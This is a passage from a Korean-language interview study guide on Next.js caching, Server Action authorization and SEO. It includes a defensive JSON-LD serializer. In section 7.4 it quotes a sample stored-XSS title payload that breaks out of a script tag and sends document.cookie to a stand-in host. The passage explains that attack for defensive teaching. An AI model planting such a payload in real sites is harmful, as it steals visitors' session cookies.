  const { id } = await params;
  const postId = Number(id);

  // [핵심 합성] 원시값(postId)만 경계 너머로 넘기고, 서버 컴포넌트는 children 슬롯으로 주입
  return (
    <main>
      <h1>게시글 #{postId}</h1>
      <ClientModalShell postId={postId}>
        <ServerComments postId={postId} />
      </ClientModalShell>
    </main>
  );
}

declare function queryCommentsFromDb(postId: number): Promise<readonly CommentRow[]>;
```

> **10초 치트시트 (Quick Recall)**
> * **[면접 1문장 핵심 답변]** RSC는 서버에서만 실행된 결과를 Flight 페이로드로 직렬화해 클라이언트로 보내므로 `"use client"` 경계 `props`에는 원시값·평면 객체·Server Action만 전달할 수 있으며, 서버 전용 컴포넌트는 직접 `import`하는 대신 `children` 슬롯으로 주입해야 번들 유입 없이 상태를 결합할 수 있습니다.
> * **[선택 기준 / 트레이드오프]** `"use client"` 경계는 컴포넌트 트리의 가능한 말단(Leaf)으로 내릴수록 번들 크기가 줄어들지만, 너무 많은 Client Island에 대용량 객체를 넘기면 HTML과 Flight 페이로드에 데이터가 중복 직렬화되므로 필요한 원시 필드만 추려서 전달합니다.
> * **[실무·코딩 체크리스트]** DB 클라이언트나 비밀 API 키를 다루는 유틸리티 파일 상단에는 `import 'server-only'` 패키지를 선언해 실수로 `"use client"` 파일에서 `import`하는 순간 빌드 에러로 즉시 차단합니다.

---

<a id="react-cache-vs-cachetag-and-error-cache"></a>
### `7.2` 요청 내 중복 제거(`React.cache`) vs 교차 요청 태그 캐시(`cacheTag`)와 에러 캐시 오염 방지

> **버전 주의:** `"use cache"` 지시어와 `cacheTag`, 활성화 플래그(`cacheComponents` 등)는 Next.js 15.x~16 계열에서 이름과 안정화 단계가 바뀌어 온 영역입니다. 아래 설명은 "교차 요청 공유 캐시 + 태그 무효화"라는 **개념 모델**을 기준으로 하며, 실제 적용 전에는 사용하는 Next.js 버전의 공식 문서로 API 형태를 확인하십시오.

**인과 도입**
Server Component에서는 각 컴포넌트가 필요한 데이터를 자기 함수 안에서 직접 `await getPost(id)`로 조회할 수 있어 Props Drilling이 사라집니다. 그러나 한 번의 페이지 접속 요청 안에서 상단 브라우저 탭 제목을 만드는 `generateMetadata` 함수와 하단 본문을 그리는 `Page` 함수가 똑같이 `getPost(id)`를 호출하면 동일한 DB 쿼리가 중복 실행됩니다. 반대로 모든 사용자가 똑같이 보는 공지사항·게시글 목록을 요청마다 매번 DB에서 긁어오는 것도 낭비이므로, **단일 HTTP 요청 수명주기 캐시**와 **교차 요청 영속 데이터 캐시**의 생명주기를 엄격히 분리해야 합니다.

**내부 동작과 불변식**
Next.js와 React 서버 런타임의 서버 사이드 캐싱은 수명 범위(Scope)와 무효화 방식이 완전히 다른 두 계층으로 동작합니다.

1. **단일 요청 내 메모이제이션 (`React.cache(fn)`):**
   데이터 조회 함수를 `const getPostCached = cache(getPost)`로 감싸면, **단 한 번의 들어온 HTTP 요청을 렌더링하는 동안만** 동일한 인자(`id`)에 대한 결과 Promise를 메모리에 공유해 DB 왕복을 딱 1회로 병합(Request Deduplication)합니다. 해당 HTTP 응답 스트림이 끝나면 캐시 메모리도 즉시 함께 폐기되므로 다른 사용자 요청과 데이터가 섞이거나 오래된(Stale) 데이터가 남을 위험이 전혀 없습니다.
2. **교차 요청 공유 데이터 캐시 (`"use cache"` + `cacheTag` / `revalidateTag`):**
   반면 여러 사용자의 서로 다른 HTTP 요청 사이에서도 결과를 영속 공유해야 하는 목록·집계 쿼리에는 `"use cache"` 지시어와 논리적 꼬리표인 `cacheTag('posts')`를 부여합니다. 이후 게시글 작성·수정·삭제 같은 데이터 변경(Mutation)이 커밋된 직후 서버에서 `revalidateTag('posts')`를 호출하면, 시간 만료를 기다릴 필요 없이 해당 태그가 붙은 캐시 스냅샷만 정밀하게 즉시 무효화(On-demand Invalidation)합니다.

**실무 장애 시나리오 & 라이브 코딩 레퍼런스**
실무 운영에서 치명적인 장애를 부르는 두 가지 캐시 함정이 있습니다.
* **404 / 일시적 에러 응답의 장기 캐시 오염 (Cache Poisoning):** 아직 생성되지 않은 미래의 게시글 번호(`/posts/99999`) 조회 결과(`null`)나 일시적인 DB 타임아웃 응답까지 무심코 영속 데이터 캐시(`"use cache"`)에 태워버리면, 1분 뒤 실제로 99999번 글이 작성되거나 DB가 정상 복구된 이후에도 캐시가 만료될 때까지 모든 사용자에게 계속 `404`가 반환되는 장애가 발생합니다. 따라서 가변 단건 상세 조회나 미존재 가능성이 있는 조회에는 `React.cache`를 통한 **단일 요청 내 중복 제거만 적용**하고 에러·`null` 응답이 영속 캐시에 고정되지 않게 격리해야 합니다.
* **쓰기 경로 태그 무효화 누락:** 게시글 생성 함수에서 DB `INSERT`만 수행하고 `revalidateTag('posts')`를 빠뜨리면, 작성자가 목록 화면으로 돌아갔을 때 방금 쓴 자기 글이 보이지 않아 등록이 실패한 줄 알고 전송 버튼을 여러 번 연타해 중복 게시글을 양산하게 됩니다.

```ts
import { cache } from 'react';
import { cacheTag, revalidateTag } from 'next/cache';

export interface PostSummary {
  readonly id: number;
  readonly title: string;
}

export interface PostDetail extends PostSummary {
  readonly body: string;
  readonly authorId: string;
}

// 1. 교차 요청 공유 캐시: 여러 사용자가 반복 조회하는 목록에 태그 부여
export async function listPublishedPosts(): Promise<readonly PostSummary[]> {
  'use cache';
  cacheTag('posts');
  return db.query<PostSummary>('SELECT id, title FROM posts ORDER BY id DESC LIMIT 50');
}

// 2. 단일 HTTP 요청 내 중복 제거: generateMetadata와 Page 본문이 같은 요청에서 호출할 때 DB 왕복 1회 보장
//    (응답 종료 시 즉시 소멸하므로 404 null 응답이나 일시 장애가 영속 캐시를 오염시키지 않음!)
export const getPostDetailCached = cache(async (postId: number): Promise<PostDetail | null> => {
  return db.queryOne<PostDetail>(
    'SELECT id, title, body, author_id AS "authorId" FROM posts WHERE id = ?',
    [postId],
  );
});

// 3. 쓰기 트랜잭션 직후 정밀 태그 무효화
export async function createPostAndInvalidate(input: {
  readonly title: string;
  readonly body: string;
  readonly authorId: string;
}): Promise<number> {
  const newId = await db.insertPost(input);
  // 목록 캐시를 즉시 무효화하여 이동 직후 최신 글 노출 보장
  revalidateTag('posts');
  return newId;
}

declare const db: {
  query<T>(sql: string): Promise<readonly T[]>;
  queryOne<T>(sql: string, params: readonly unknown[]): Promise<T | null>;
  insertPost(input: { title: string; body: string; authorId: string }): Promise<number>;
};
```

> **10초 치트시트 (Quick Recall)**
> * **[면접 1문장 핵심 답변]** `React.cache`는 단일 HTTP 요청 렌더링 수명주기 동안만 중복 호출을 1회로 병합한 뒤 소멸하고, `cacheTag` 기반 데이터 캐시는 여러 요청 간에 영속 공유되므로 쓰기 직후 `revalidateTag`로 무효화하되 단건 404나 실패 응답은 장기 캐시에서 제외해 캐시 오염을 막아야 합니다.
> * **[선택 기준 / 트레이드오프]** 사용자별 개인화 데이터나 미존재(`404`) 가능성이 높은 단건 상세 조회는 `React.cache`만 적용하고, 공용 목록·카테고리 트리는 `cacheTag` 영속 캐시와 쓰기 시점 무효화를 짝지어 DB 부하와 데이터 정합성을 동시에 잡습니다.
> * **[실무·코딩 체크리스트]** `React.cache` 역시 인자 동등성을 `Object.is`로 비교하므로 인자로 `{ id: 1 }` 같은 새 객체 리터럴을 넘기면 캐시가 매번 빗나가며, 반드시 `number`·`string` 원시값을 인자로 설계해야 합니다.

---

<a id="server-actions-security-and-303-redirect"></a>
### `7.3` `"use server"` Server Action 보안 위협 모델과 점진적 향상 (`303 See Other`)

**인과 도입**
전통적인 웹 개발에서는 데이터를 수정하기 위해 별도의 REST API 라우트(`POST /api/posts/[id]/delete`)를 만들고 클라이언트에서 `fetch()` 보일러플레이트를 작성해야 했습니다. React와 Next.js의 **`"use server"` Server Action**은 서버 함수를 마치 로컬 TypeScript 함수처럼 `<form action={deleteAction}>`에 바로 연결해 이 과정을 단축하지만, 이 문법적 편리함 때문에 **"외부에 노출된 공개 HTTP 엔드포인트"**라는 본질을 잊는 순간 심각한 보안 사고가 발생합니다.

**선행 기저: 브라우저 네이티브 `<form>` 제출과 PRG (`303 See Other`) 패턴**
프론트엔드 미경험자를 위해 브라우저가 HTML `<form>`을 처리하는 기본 프로토콜을 먼저 짚습니다.
* JS 번들이 아직 다운로드되지 않았거나 네트워크가 불안정한 환경에서도 브라우저의 기본 `<form method="POST">`는 동작합니다.
* 단, 서버가 `POST` 요청을 처리한 뒤 곧바로 `200 OK` HTML 화면을 응답해 버리면, 사용자가 그 화면에서 브라우저 **새로고침(`F5`)**을 눌렀을 때 *"양식을 다시 제출하시겠습니까?"* 경고와 함께 동일한 `POST` 요청(중복 결제·중복 삭제)이 재전송됩니다.
* 이를 막는 웹 표준이 **PRG(Post-Redirect-Get) 패턴**입니다. 서버가 `POST` 처리를 마친 직후 HTTP 상태 코드 **`303 See Other`**와 이동할 `Location` 헤더를 반환하면, 브라우저는 히스토리를 안전한 `GET` 페이지 요청으로 전환하여 새로고침 중복 전송을 차단하고 JS가 꺼진 상태에서도 완벽히 동작하는 **점진적 향상(Progressive Enhancement)**을 완성합니다.

**내부 동작과 불변식**
`"use server"`가 붙은 모든 함수는 빌드 타임에 고유 Action ID가 부여된 **공개 HTTP `POST` RPC 엔드포인트**로 변환됩니다.

1. **바인딩 클로저 암호화와 위변조 한계:**
   Server Component 안에서 서버 액션을 정의하거나 `.bind(null, post.id)`로 외부 클로저 변수(예: `postId`)를 캡처해 `<form>`에 내려보내면, 프레임워크는 클라이언트가 그 값을 임의로 고치지 못하도록 서버의 대칭키로 값을 **암호화(Encryption)하여 `<input type="hidden">` 필드에 심어 보낸 뒤 제출 시 복호화**합니다.
2. **공개 엔드포인트 위협 모델 (재인증·재인가 필수 불변식):**
   중요한 점은 **화면 UI에서 삭제 버튼을 조건부로 숨겼다고 해서 서버 액션 호출까지 막히지 않는다**는 사실입니다. 공격자는 언제든 `curl`이나 브라우저 개발자 도구로 Action ID와 `FormData`/인자 페이로드를 직접 조립해 해당 URL로 `POST` 요청을 쏠 수 있습니다. 따라서 모든 Server Action 함수의 최상단에서는 외부 REST 컨트롤러와 똑같이 매번 다음 3단 검증을 직접 수행해야 합니다.
   * **인증(Authentication, `401`):** 현재 요청 쿠키/세션(`getSession()`)으로부터 호출자가 로그인된 사용자인지 확인합니다.
   * **인가 및 소유권 검증(Authorization, `403`):** 대상 리소스(`post`)를 DB에서 직접 조회해 `post.authorId === session.userId`인지 확인하여 타인의 리소스를 조작하는 **BOLA/IDOR(객체 수준 권한 우회)** 취약점을 차단합니다.
   * **런타임 입력 스키마 검증:** TypeScript 타입(`postId: number`)은 컴파일 후 사라지므로 런타임에 악성 문자열이나 음수·`NaN`이 들어오지 않았는지 직접 검증합니다.

**실무 장애 시나리오 & 라이브 코딩 레퍼런스**
실무에서 Server Action의 클로저나 인자에 `isAdmin: boolean`이나 결제 금액 `price: number`를 바인딩해 넘긴 뒤 액션 내부에서 DB 재조회 없이 그 값을 그대로 믿고 처리하면 권한 탈취와 금액 변조에 그대로 뚫립니다. 또한 Next.js의 `redirect('/posts')`는 내부적으로 특수 제어용 예외(`NEXT_REDIRECT`)를 `throw`하여 `303 See Other` 응답을 만드는 방식으로 동작하므로, `try { ... redirect('/posts'); } catch (e) {}`처럼 무분별한 `try/catch` 블록 안에 가두면 리다이렉트 신호가 삼켜져 페이지 이동이 멈춘다는 구현 디테일까지 정확히 숙지해야 합니다.

```tsx
'use server';

import { revalidateTag } from 'next/cache';
import { redirect } from 'next/navigation';

export type ActionErrorResult =
  | { readonly status: 400; readonly error: string }
  | { readonly status: 401; readonly error: string }
  | { readonly status: 403; readonly error: string }
  | { readonly status: 404; readonly error: string };

// 공개 POST 엔드포인트로 노출되는 Server Action의 표준 방어 템플릿
export async function deletePostAction(formData: FormData): Promise<ActionErrorResult> {
  // 1. 런타임 입력값 파싱 및 검증 (TS 타입에만 의존 금지!)
  const rawId = formData.get('postId');
  const postId = typeof rawId === 'string' ? Number(rawId) : NaN;
  if (!Number.isInteger(postId) || postId <= 0) {
    return { status: 400, error: '유효하지 않은 게시글 식별자입니다.' };
  }

  // 2. 인증(401) 검증: 매 호출마다 서버 세션 직접 확인
  const session = await getSession();
  if (!session) {
    return { status: 401, error: '로그인이 필요합니다.' };
  }

  // 3. 리소스 존재(404) 및 소유권 인가(403, BOLA/IDOR 방어) 검증
  const post = await getPostById(postId);
  if (!post) {
    return { status: 404, error: '존재하지 않는 게시글입니다.' };
  }
  if (post.authorId !== session.userId) {
    return { status: 403, error: '삭제 권한이 없습니다.' };
  }

  // 4. DB 상태 변이 및 연관 태그 캐시 즉시 무효화
  await deletePostFromDb(postId);
  revalidateTag('posts');

  // 5. try/catch 바깥에서 redirect 호출 -> 303 See Other 응답으로 PRG 패턴 및 무JS 환경 지원 완성
  redirect('/posts');
}

declare function getSession(): Promise<{ readonly userId: string } | null>;
declare function getPostById(id: number): Promise<{ readonly id: number; readonly authorId: string } | null>;
declare function deletePostFromDb(id: number): Promise<void>;
```

> **10초 치트시트 (Quick Recall)**
> * **[면접 1문장 핵심 답변]** 모든 `"use server"` Server Action은 외부에서 임의 페이로드로 직접 호출 가능한 공개 HTTP `POST` 엔드포인트이므로 액션 내부에서 매번 인증(`401`)·소유권 인가(`403`)·런타임 입력 검증을 다시 수행해야 하며, `<form action>`과 `redirect`(`303 See Other`)를 결합해 새로고침 중복 전송을 막고 JS 로드 전 점진적 향상을 보장합니다.
> * **[선택 기준 / 트레이드오프]** 페이지 이동이 수반되는 생성·삭제는 `revalidateTag` + `redirect`로 PRG 흐름을 따르고, 현재 화면에 머무는 인라인 좋아요·필드 수정은 상태 객체를 반환해 `useActionState`로 피드백을 표시합니다.
> * **[실무·코딩 체크리스트]** Server Action이 클로저로 캡처한 외부 객체 전체가 암호화되어 클라이언트로 왕복 전송되므로, 큰 `post` 객체 전체 대신 `const postId = post.id`처럼 필요한 최소 식별자만 추출한 뒤 클로저에 바인딩해야 페이로드 유출과 비대화를 막을 수 있습니다.

---

<a id="ssr-seo-soft-404-canonical-jsonld-xss"></a>
### `7.4` SSR 검색엔진 규약(Soft 404 · `noindex` · `canonical`)과 JSON-LD Stored XSS 차단

**인과 도입**
SSR과 RSC를 도입하는 가장 큰 비즈니스 이유 중 하나는 검색엔진 최적화(SEO)와 안전한 공개 문서 제공입니다. 그러나 서버가 HTML을 내려줄 때 HTTP 상태 코드와 크롤러 제어 규약을 잘못 조합하면 검색 노출이 망가지고, 검색엔진용 구조화 데이터(`JSON-LD`)를 삽입할 때 HTML 파서의 동작 규칙을 간과하면 모든 방문자의 브라우저에서 악성 스크립트가 실행되는 **Stored XSS(저장형 크로스 사이트 스크립팅)** 보안 사고가 터집니다.

**선행 기저: 검색엔진 크롤러의 동작과 HTML 파서 탈출(XSS) 원리**
프론트엔드·웹 경험이 없는 개발자를 위해 두 가지 브라우저·크롤러 기본 규칙을 정리합니다.
* **크롤링(Crawling) vs 색인(Indexing):** 검색 봇이 페이지에 접속해 HTML을 읽어 가는 단계가 크롤링(`robots.txt`가 제어)이고, 읽은 문서를 검색 결과 DB에 등록하는 단계가 색인(`<meta name="robots" content="noindex">`가 제어)입니다.
* **HTML 파서의 `<script>` 우선 규칙과 XSS:** 브라우저는 기본적으로 React의 JSX 텍스트 출력(`{userInput}`)에서 `<`, `>` 문자를 `&lt;`, `&gt;`로 자동 이스케이프해 스크립트 주입(XSS)을 막아줍니다. 하지만 개발자가 검색엔진용 메타데이터를 넣기 위해 `<script type="application/ld+json">` 태그 내부에 원시 문자열(`dangerouslySetInnerHTML`)을 직접 주입할 때는 **JS/JSON 파서보다 브라우저의 HTML 파서가 먼저 동작**합니다. HTML 파서는 `<script>` 내부의 JSON 문법을 전혀 이해하지 못한 채 오직 **`</script>`라는 문자열 패턴이 나타나는 순간 스크립트 블록을 즉시 닫아버리고 그 뒤의 문자열을 실제 HTML과 실행 스크립트로 해석**합니다.

**내부 동작과 불변식**
공개 웹 서비스를 배포할 때 반드시 지켜야 할 3대 SSR 메타데이터·보안 규약은 다음과 같습니다.

1. **Soft 404 방지 (`notFound()` 호출):**
   삭제되었거나 존재하지 않는 상품 URL(`/products/deleted-99`)에 접속했을 때, 컴포넌트가 단순히 `<div>상품이 없습니다</div>`만 반환하면 서버의 HTTP 응답 상태 코드는 여전히 **`200 OK`**로 내려갑니다. 검색엔진은 이를 **Soft 404(내용은 에러인데 상태 코드는 성공인 불량 문서)**로 판정해 사이트 전체의 크롤링 예산을 깎고 빈 페이지를 색인에 올리므로, 반드시 프레임워크의 `notFound()`를 호출해 실제 HTTP `404` 상태와 `noindex` 메타데이터를 반환해야 합니다.
2. **`noindex`와 `robots.txt` 차단 충돌 금지 및 `canonical` 정규화:**
   로그인(`/login`)이나 글 수정(`/edit`) 페이지를 검색 결과에서 빼려고 `robots.txt`에 `Disallow: /login`을 적어 크롤러의 접근 자체를 막아버리면, **검색 봇이 페이지에 들어오지 못해 HTML 내부의 `<meta name="robots" content="noindex">` 지시어를 읽을 수 없게 됩니다**. 그 결과 다른 사이트에 걸린 외부 링크만으로 해당 URL이 제목 없이 검색 결과에 그대로 노출됩니다. 따라서 비색인 공개 경로는 `robots.txt`로 막지 않고 크롤링을 허용한 상태에서 HTML 응답에 `noindex` 메타 태그를 내려보내야 하며, 광고 추적 쿼리(`?utm_source=kakao&ref=1`)가 붙은 중복 URL들은 쿼리 스트링과 후행 슬래시를 제거한 단일 **`canonical`(대표) URL**로 통합해야 검색 점수가 분산되지 않습니다.
3. **JSON-LD 구조화 데이터의 유니코드 이스케이프 규약:**
   게시글 제목에 악성 사용자가 `</script><script>fetch('[https://evil.example/steal?c='+document.cookie](https://evil.example/steal?c='+document.cookie))</script>`라는 문자열을 입력해 저장했다고 가정해 봅시다. 서버에서 `JSON.stringify(jsonLdData)`만 호출해 `<script type="application/ld+json">` 안에 넣으면, `JSON.stringify`는 큰따옴표(`"`)만 `\"`로 바꿀 뿐 **`</script>`는 그대로 통과**시켜 이 페이지를 여는 모든 방문자의 브라우저에서 악성 스크립트가 즉시 실행됩니다(Stored XSS).
   해결책은 `JSON.stringify` 결과 문자열에서 `<`, `>`, `&` 및 줄바꿈 구분자(`\u2028`, `\u2029`)를 각각 **`\u003c`, `\u003e`, `\u0026` 유니코드 시퀀스로 치환**하는 것입니다. JSON 표준 명세상 `"\u003c/script\u003e"`를 파싱한 값과 `"</script>"`를 파싱한 값은 100% 동일하므로 검색엔진 파싱 결과는 그대로 유지하면서 HTML 파서의 태그 탈출은 차단됩니다.

**실무 장애 시나리오 & 라이브 코딩 레퍼런스**
아래 코드는 Part 6(`7.2`)의 `getPostDetailCached` 요청 내 중복 제거와 Soft 404 처리, `canonical` URL 정규화, 그리고 JSON-LD Stored XSS 방어 직렬화기를 하나로 통합한 프로덕션 표준 구현입니다.

```tsx
import type { Metadata } from 'next';
import { notFound } from 'next/navigation';
import { getPostDetailCached } from './post-queries';

// 1. HTML 파서 탈출(Stored XSS)을 차단하는 JSON-LD 안전 직렬화기
export function serializeSafeJsonLd(data: unknown): string {
  return JSON.stringify(data)
    .replace(/</g, '\\u003c')
    .replace(/>/g, '\\u003e')
    .replace(/&/g, '\\u0026')
    .replace(/\u2028/g, '\\u2028')
    .replace(/\u2029/g, '\\u2029');
}

// 2. 쿼리 파라미터(?utm_...)와 중복 슬래시를 제거해 색인 분산을 막는 Canonical URL 빌더
export function buildCanonicalUrl(origin: string, rawPath: string): string {
  const pathWithoutQuery = rawPath.split(/[?#]/, 1)[0] ?? '/';
  const normalizedPath = pathWithoutQuery.replace(/\/+$/, '') || '/';
  const cleanOrigin = origin.replace(/\/+$/, '');
  return `${cleanOrigin}${normalizedPath.startsWith('/') ? normalizedPath : `/${normalizedPath}`}`;
}

// 3. generateMetadata와 Page 본문이 React.cache로 단일 DB 쿼리를 공유하며 Soft 404까지 일관 처리
export async function generateMetadata({
  params,
}: {
  readonly params: Promise<{ id: string }>;
}): Promise<Metadata> {
  const { id } = await params;
  const post = await getPostDetailCached(Number(id));

  if (!post) {
    return {
      title: '페이지를 찾을 수 없습니다',
      robots: { index: false, follow: false }, // 미존재 리소스 색인 차단
    };
  }

  return {
    title: post.title,
    alternates: {
      canonical: buildCanonicalUrl('https://techblog.example.com', `/posts/${post.id}`),
    },
  };
}

export default async function SafeArticlePage({
  params,
}: {
  readonly params: Promise<{ id: string }>;
}) {
  const { id } = await params;
  // generateMetadata에서 이미 호출했으므로 DB 재왕복 없이 메모리 캐시에서 즉시 반환됨
  const post = await getPostDetailCached(Number(id));

  // HTTP 200 빈 화면(Soft 404) 대신 실제 HTTP 404 응답으로 즉시 전환
  if (!post) {
    notFound();
  }

  const articleJsonLd = {
    '@context': 'https://schema.org',
    '@type': 'Article',
    headline: post.title, // 악성 '</script><script>...' 문자열이 들어있어도 아래 직렬화기가 무력화함
  };

  return (
    <article>
      <script
        type="application/ld+json"
        dangerouslySetInnerHTML={{ __html: serializeSafeJsonLd(articleJsonLd) }}
      />
      <h1>{post.title}</h1>
      <p>{post.body}</p>
    </article>
  );
}
```

> **10초 치트시트 (Quick Recall)**
> * **[면접 1문장 핵심 답변]** 미존재 리소스는 `notFound()`로 실제 HTTP `404`와 `noindex`를 반환해 Soft 404를 막고, 비색인 페이지는 크롤러가 `noindex` 태그를 읽을 수 있도록 `robots.txt` 차단을 피해야 하며, `<script>` 내부 JSON-LD는 `<`, `>`, `&`를 `\u003c` 등으로 유니코드 이스케이프해야 `</script>` 탈출 기반 Stored XSS를 차단할 수 있습니다.
> * **[선택 기준 / 트레이드오프]** 크롤러의 서버 트래픽 부하 자체를 막아야 하는 내부 API 경로(`/api/*`)는 `robots.txt` `Disallow`를 쓰고, 검색 결과 노출만 확실히 제거해야 하는 웹 페이지(`/login`, `/draft/*`)는 크롤링을 열어둔 채 HTML 메타 `noindex`를 부여합니다.
> * **[실무·코딩 체크리스트]** 코드베이스에서 `dangerouslySetInnerHTML`을 검색했을 때 사용자 입력값이 포함된 `JSON.stringify` 결과가 이스케이프 유틸리티 없이 바로 들어가 있다면 즉시 수정해야 하는 P0 보안 취약점입니다.

---

### 구획 8 — 10초 치트시트 & 면접 방어선

| 구분 축 | 핵심 동작 메커니즘 | 프로덕션 장애 시나리오 | 실무 방어 패턴 |
| :--- | :--- | :--- | :--- |
| **RSC Flight 경계와 `children` 슬롯** | Server Component는 서버에서만 실행(번들 `0 bytes`)되어 Flight 페이로드 청크로 직렬화되며, `"use client"` 경계 `props`는 직렬화 가능한 타입(원시값·평면 객체·`ReactNode`·Server Action)만 허용하고 직접 `import`한 모듈은 클라이언트 번들에 편입됨 | `page.tsx` 최상단에 `"use client"`를 붙여 DB 접근·비밀 키 격리가 깨지고 JS 번들이 비대해지거나, Client 파일에서 Server Component를 직접 `import`해 에러가 나고, 다수 Client Island에 큰 객체를 넘겨 HTML·Flight 페이로드가 중복 증가함 | `"use client"` 경계를 말단(Leaf)으로 내리고 원시 식별자만 전달하며, 서버 전용 컴포넌트는 부모 RSC에서 평가해 `children` 슬롯으로 주입하고 서버 유틸리티에 `import 'server-only'`를 선언해 번들 유입 차단 |
| **요청 내(`React.cache`) vs 태그(`cacheTag`) 캐시** | `React.cache(fn)`는 단일 HTTP 요청 렌더링 동안만 `Object.is` 인자 동등성으로 결과 Promise를 공유한 뒤 소멸하고, `"use cache"` + `cacheTag`는 요청 간 결과를 영속 공유하며 `revalidateTag`로 온디맨드 무효화 | 미존재 단건(`null`·`404`)이나 일시 DB 타임아웃까지 영속 캐시에 넣어 복구·생성 뒤에도 `404`가 반환되는 캐시 오염이 발생하거나, 쓰기 후 `revalidateTag` 누락으로 구목록 노출 및 중복 제출 유발(`React.cache`에 새 객체 인자 전달 시 캐시 미스) | 가변 단건·개인화 조회는 `React.cache`(+ `number`·`string` 원시 인자)로 요청 내 중복만 병합해 실패 응답 고정을 막고, 공용 목록·집계는 `cacheTag`와 쓰기 직후 `revalidateTag` 무효화를 쌍으로 구성 |
| **Server Action 보안과 PRG (`303 See Other`)** | `"use server"` 함수는 고유 Action ID를 가진 공개 HTTP `POST` RPC 엔드포인트로 컴파일되고 바인딩 클로저는 암호화 왕복하며, `<form action>` + `redirect()`는 `NEXT_REDIRECT` 제어 예외로 `303 See Other` PRG 응답을 생성해 무JS 점진적 향상 지원 | UI에서 버튼을 숨겼거나 클로저·인자에 `isAdmin`·`price`를 넘겼다는 이유로 액션 내부 검증을 생략해 `curl` 직접 `POST` 호출에 의한 BOLA/IDOR 권한 우회·변조가 터지거나, `redirect()`를 `try / catch` 안에 가둬 리다이렉트가 삼켜짐 | 모든 Server Action 최상단에서 매번 인증(`401`)·DB 기반 소유권 인가(`403`)·런타임 스키마 검증(`400`)을 수행하고, 클로저에는 최소 식별자(`post.id`)만 추출 바인딩하며, `redirect()`는 `try / catch` 바깥에서 호출 |
| **SSR SEO 규약과 JSON-LD Stored XSS 차단** | `notFound()`는 실제 HTTP `404`와 `noindex`를 반환하고, 크롤러는 `robots.txt`로 크롤링이 허용되어야 HTML 내 `noindex`를 읽을 수 있으며, `<script type="application/ld+json">` 내부에서는 HTML 파서가 JSON 파서보다 먼저 `</script>`를 만나 블록을 닫음 | 미존재 페이지에 `200 OK` 빈 화면(Soft 404)을 내려 크롤링 예산을 깎거나, 비색인 페이지에 `robots.txt` `Disallow`를 걸어 `noindex` 미수집으로 검색에 노출되거나, `JSON.stringify`만 쓴 JSON-LD에 악성 `</script><script>...` 입력이 들어가 Stored XSS 실행 | 미존재 리소스는 `notFound()` 호출, 비색인 웹 페이지는 크롤링을 열어둔 채 `noindex` + 쿼리·후행 슬래시를 제거한 `canonical` URL 부여, JSON-LD 직렬화 시 `<`·`>`·`&`·`\u2028`·`\u2029`를 `\u003c`·`\u003e`·`\u0026` 등으로 유니코드 이스케이프 |

> **면접 꼬리질문 1문장 방어선**
> * **Q. `"use client"` 모달 컴포넌트 안에서 서버 전용 `<ServerComments />`를 직접 `import`하지 않고 왜 `children` 슬롯으로 넘겨야 하나요?**
>   **A.** `"use client"` 파일이 직접 `import`하는 하위 모듈은 모두 클라이언트 번들 그래프에 편입되어 DB 드라이버·비밀 키 노출이나 빌드 오류를 일으키지만, 부모 Server Component가 `<ServerComments />`를 먼저 평가해 `children` prop(Flight 청크)으로 주입하면 클라이언트 번들 유입 없이 상태를 결합할 수 있기 때문입니다.
> * **Q. `generateMetadata`와 `Page`에서 동일한 DB 조회를 공유할 때 `"use cache"` 대신 `React.cache`를 써야 하는 상황은 언제인가요?**
>   **A.** 단건 상세 조회처럼 `null`(`404`)이나 일시 DB 장애 응답이 나올 수 있거나 사용자별 데이터인 경우 교차 요청 캐시에 태우면 실패 응답이 다른 요청까지 오염시키므로, 단일 HTTP 요청 렌더링 종료와 함께 즉시 소멸하는 `React.cache`로 요청 내 중복만 병합해야 합니다.
> * **Q. `<script type="application/ld+json">`에 `JSON.stringify(data)` 결과를 그대로 삽입하면 왜 Stored XSS 취약점이 생기나요?**
>   **A.** 브라우저의 HTML 파서는 `<script>` 내부의 JSON 문법을 이해하지 못한 채 `</script>` 문자열 패턴을 만나는 즉시 스크립트 블록을 닫고 뒤이어 오는 문자열을 실행 스크립트로 해석하므로, `<`·`>`·`&` 등을 `\u003c`·`\u003e`·`\u0026` 유니코드 시퀀스로 이스케이프해 직렬화해야 합니다.

---

# Part 7. 프론트엔드 시스템 설계(RADIO)와 실전 UI · 캐시 엔지니어링 (축 8 ~ 10)

## 구획 9. 프론트엔드 시스템 설계 프레임워크(RADIO)와 상태 책임 분리 (`8.1 → 8.1`)

<a id="ui-vs-server-state-and-radio-framework"></a>
### `8.1` UI State vs Server State 분리와 RADIO 프레임워크 5단계 설계 표준

**인과 도입**
Part 1부터 Part 6까지 브라우저 파이프라인, Fiber 스케줄러, Hooks 불변식, 렌더링 Bailout, Streaming SSR, 그리고 RSC 보안 경계까지 프레임워크를 움직이는 모든 코어 부품이 완성되었습니다. 이제 시니어 기술 면접(Front-End System Design)과 실무 테크 스펙 작성 단계에서는 이 개별 원리들을 조합해 **"실시간 뉴스피드를 설계하라"**거나 **"대용량 검색 자동완성 위젯을 설계하라"**는 제품 단위의 아키텍처 문제를 풀어야 합니다.

**선행 브리지: 백엔드 설계와의 차이와 클라이언트 상태의 이원화**
백엔드 시스템 설계 면접이 트래픽 분산(Load Balancing), 데이터베이스 샤딩(Sharding), 메시지 큐 처리량에 집중한다면, 프론트엔드 시스템 설계는 **단일 사용자 디바이스 안에서의 렌더링 프레임 방어, 네트워크 지연 은폐, 상태 정합성, 그리고 접근성(UX)** 트레이드오프를 구조화하는 데 집중합니다. 이때 아키텍처의 첫 단추는 클라이언트 메모리에 올라오는 상태를 성격에 따라 두 갈래로 엄격히 분리하는 것입니다.

* **UI State (클라이언트 고유 상태):** 모달 열림 여부, 현재 입력 중인 검색창 문자열, 선택된 탭처럼 브라우저 안에서만 탄생하고 클라이언트가 100% 소유권을 갖는 동기적 상태입니다 (`useState`, `Context` 등으로 관리).
* **Server Cache State (서버 데이터 스냅샷):** 게시글 목록, 사용자 프로필처럼 원본(Single Source of Truth)이 원격 DB에 있고 클라이언트는 단지 네트워크 왕복을 줄이기 위해 잠시 빌려와 캐싱해 둔 비동기 스냅샷입니다 (수명주기 만료, 중복 요청 제거, 백그라운드 재검증, 낙관적 업데이트가 핵심 과제).

**내부 동작과 불변식**
모호한 요구사항 앞에서 곧바로 컴포넌트 코드나 상태 스토어 구조부터 그리기 시작하면 대용량 DOM 병목이나 네트워크 레이스 컨디션을 반드시 놓치게 됩니다. 이를 방지하고 설계 논의를 빈틈없이 전개하는 프론트엔드 표준 방법론이 **RADIO 프레임워크 5단계**입니다.

